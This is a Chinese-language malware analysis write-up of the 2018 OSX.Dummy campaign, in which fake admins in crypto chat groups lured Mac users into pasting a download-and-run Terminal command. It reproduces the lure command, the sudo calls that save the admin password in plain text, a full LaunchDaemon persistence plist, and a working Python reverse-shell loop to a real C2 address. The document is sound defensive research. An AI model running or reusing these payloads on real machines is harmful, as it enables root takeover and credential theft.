# [事件] OSX Dummy伪装加密货币看盘脚本诱导终端执行与交互式提权索密案

* **攻击类型**：社群身份冒充社工诱导 + 终端命令行下载执行绕过 Gatekeeper + 交互式 `sudo` 提权索密落盘 + LaunchDaemon Root 级反向 Shell 持久化
* **活跃时间与地区**：2018 年 6 月（Objective-See 于 2018 年 6 月 29 日发布分析，SANS ISC 同期披露） · 全球加密货币社区（Slack 与 Discord 聊天群组） · 发现时 VirusTotal 60 款杀毒引擎检出率为 `0/60`
* **涉事软件与样本**：
  * **恶意家族与样本名称**：`OSX.Dummy`（落地执行文件名 `script`、`/tmp/script.sh`、`/var/root/script.sh`）
  * **签名与二进制特征**：未签名 Mach-O 64 位可执行文件（`x86_64`，`errSecCSUnsigned`，无 entitlements）；体积约 `33.78 MB`（`34M`，静态编译打包 OpenSSL 与 V8 等运行库）
  * **持久化与凭据窃取落盘路径**：凭据明文转储文件 `/tmp/dumpdummy`；系统级启动守护进程 `/Library/LaunchDaemons/com.startup.plist`（Label: `com.startup`），指向 `/var/root/script.sh`
  * **C2 服务器**：`185.243.115.230:1337`（Python 交互式反向 Shell）
  * **样本 SHA-256 哈希**：`ced05b1f429ade707691b04f59d7929961661963311b768d438317f4d3d82953`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：加密社群冒充管理员投放终端单行命令

* **行为序列与强迫交互**：
  1. 攻击者潜入加密货币相关的 Slack 或 Discord 聊天群组，冒充群组管理员或核心关键人物（admins or key people）。
  2. 伪装者向群内 Mac 用户分享一段简短的命令行脚本代码片段，诱导受害者打开本地 Terminal（终端）直接粘贴并执行。
* **真实诱骗原话 / 界面文案**：

> **【社群聊天诱骗投递的终端执行指令】**
> * `$ cd /tmp && curl -s curl $MALICIOUS_URL > script && chmod +x script && ./script`

#### 阶段 2：终端手动执行未签名二进制直接绕过 Gatekeeper

* **行为序列与强迫交互**：
  1. 受害者在终端执行命令后，从远程拉取一个体积高达 `34 MB`（`33.78 MB`）且无任何开发者签名的 64 位 Mach-O 可执行文件至 `/tmp/script`，并通过 `chmod +x` 赋予可执行权限后直接启动。
  2. 由于下载与启动均由用户在命令行中直接完成，完全未经过浏览器下载打标与 LaunchServices 启动链路，macOS Gatekeeper 未被触发；加之该样本在披露时于 VirusTotal 上检出率为 `0/60`，未签名二进制得以无阻运行。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段独立弹窗话术。

![阶段 2 实景（报告原图）：WhatsYourSign 查验 /Users/patrick/Downloads/OSX.Dummy/script 为未签名 Mach-O 可执行文件（errSecCSUnsigned）](../../../../assets/report_screenshots/p1_perm/objective-see-org-e8092efa2a_f10a1a3c.png)

![阶段 2 实景（报告原图）：VirusTotal 检测页面显示 SHA-256 为 ced05b1f... 的 33.78 MB 样本检出率为 0/60](../../../../assets/report_screenshots/p1_perm/objective-see-org-e8092efa2a_66cbd2e9.png)

#### 阶段 3：调用交互式 `sudo` 提示套取管理员密码并明文落盘

* **行为序列与强迫交互**：
  1. 恶意程序在终端运行后，主动调用 `/usr/bin/sudo -S -p #node-sudo-passwd# chown root /tmp/script.sh`，试图将 `/tmp/script.sh` 的文件所有者改为 `root`。
  2. 该操作迫使终端内弹出密码输入提示，由于用户本就处于在终端主动粘贴执行“管理/修复命令”的上下文中，极易顺从输入本机管理员密码。
  3. 恶意程序捕获输入的管理员密码后，立即将其明文写入本地文件 `/tmp/dumpdummy`（例如演示环境记录到的明文密码 `hunter2`），随后再次调用 `sudo -S -p #node-sudo-passwd# chmod +x /tmp/script.sh` 赋予脚本可执行权限。
* **真实诱骗原话 / 界面文案**：

> **【终端交互式 `sudo` 提权提示标记（`-p` 参数自定义提示符）】**
> * `#node-sudo-passwd#`

#### 阶段 4：注册 `LaunchDaemon` 建立 Root 级持久反向 Shell

* **行为序列与强迫交互**：
  1. 取得 `root` 权限后，恶意程序将 `/tmp/script.sh` 移动至 `/var/root/script.sh`。
  2. 在 `/tmp/com.startup.plist` 生成属性列表文件后将其移至 `/Library/LaunchDaemons/com.startup.plist`，将属主修改为 `root`，并调用 `launchctl load -w /Library/LaunchDaemons/com.startup.plist` 立即加载激活（`RunAtLoad` 与 `KeepAlive` 均为 `true`）。
  3. `/var/root/script.sh` 在死循环中每 5 秒调用一次 Python 单行脚本，向 `185.243.115.230:1337` 发起 TCP 连接，将标准输入/输出/错误（fd `0`、`1`、`2`）重定向至套接字并启动 `/bin/sh -i`，使攻击者获得感染主机永久的 `root` 权限交互式 Shell。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段诱骗话术（属后台持久化与远程控制阶段）。

---

### 真实样本静态逆向与代码对抗特征

* **静态链接打包膨胀特征**：
  * 尽管核心功能极其简单，但样本被编译为 `33.78 MB` 的大型 Mach-O 二进制，在 Hopper 反汇编器中可见其静态链接了大量 `OpenSSL`（如 `_OPENSSL_load_builtin_modules`、`_OPENSSL_config`）与 `V8` 等运行库（由 `sudo` 自定义提示符 `#node-sudo-passwd#` 亦印证其基于 Node.js 打包运行）。

![报告原图：Hopper 反汇编器展示 OSX.Dummy 内部静态链接的大量 OpenSSL 符号表](../../../../assets/report_screenshots/p1_perm/objective-see-org-e8092efa2a_4ce9dd20.png)

* **进程调用与提权落盘动态监测特征（ProcInfo / fs_usage）**：
```text
# 提权修改属主与权限时触发 sudo -S 读取密码
/usr/bin/sudo -S -p #node-sudo-passwd# chown root /tmp/script.sh
/usr/bin/sudo -S -p #node-sudo-passwd# chmod +x /tmp/script.sh

# 密码明文保存至 /tmp/dumpdummy
open /tmp/dumpdummy
pwrite ...

# 部署系统级 LaunchDaemon
mv "/tmp/script.sh" "/var/root/"
mv "/tmp/com.startup.plist" "/Library/LaunchDaemons/"
chown root "/Library/LaunchDaemons/com.startup.plist"
launchctl load "-w" "/Library/LaunchDaemons/com.startup.plist"
```

* **持久化配置与反向 Shell 载荷全文**：
```xml
<!-- /Library/LaunchDaemons/com.startup.plist -->
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
        <key>KeepAlive</key>
        <true/>
        <key>Label</key>
        <string>com.startup</string>
        <key>Program</key>
        <string>/var/root/script.sh</string>
        <key>RunAtLoad</key>
        <true/>
</dict>
</plist>
```
```bash
# /var/root/script.sh
#!/bin/bash
while :
do
        python -c 'import socket,subprocess,os; s=socket.socket(socket.AF_INET,socket.SOCK_STREAM); s.connect(("185.243.115.230",1337)); os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2); p=subprocess.call(["/bin/sh","-i"]);'
        sleep 5
done
```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [OSX.Dummy - new mac malware targets the cryptocurrency community - Objective-See](https://objective-see.org/blog/blog_0x32.html)
* [New macOS Malware OSX.Dummy Targets Crypto-Currency Users via Slack and Discord - SecurityWeek](https://www.securityweek.com/new-macos-malware-targets-crypto-currency-users)
